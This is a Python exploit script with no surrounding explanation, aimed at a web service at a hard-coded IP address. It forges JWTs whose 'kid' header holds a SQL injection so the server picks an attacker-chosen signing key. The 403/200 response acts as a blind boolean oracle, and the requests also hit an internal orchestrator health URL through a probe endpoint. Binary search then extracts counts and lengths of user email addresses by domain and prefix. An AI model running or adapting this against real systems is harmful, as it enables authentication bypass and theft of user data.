import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=5, sl=0.05):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=25) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.5)
        except Exception: time.sleep(0.5)
    raise RuntimeError("oracle failed")
def intval(expr,lo=0,hi=5000):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
for dom in ['example.test','continuum.test','example.com','continuum.local','example.org','test','local','internal','continuum.io']:
    try:
        n=intval(f"SELECT count(*) FROM users WHERE email LIKE '%@{dom}'",0,5000)
        print(f"@{dom}: count={n}",flush=True)
    except Exception as e: print("err",dom,e,flush=True)
for pat in ['room-%','room_%','room%','%room%@%','decision%','board%','admin%','operator%','oncall%','hq%','ceo%','chair%','board%']:
    try:
        n=intval(f"SELECT count(*) FROM users WHERE email LIKE '{pat}'",0,5000)
        print(f"email LIKE {pat}: {n}",flush=True)
    except Exception as e: print("err",pat,e,flush=True)
# group concat lengths for interesting domains
for dom in ['example.test','continuum.test']:
    try:
        L=intval(f"SELECT length(group_concat(email,'|')) FROM users WHERE email LIKE '%@{dom}'",0,3000)
        print(f"concat @{dom}: len={L}",flush=True)
    except Exception as e: print("err len",dom,e,flush=True)
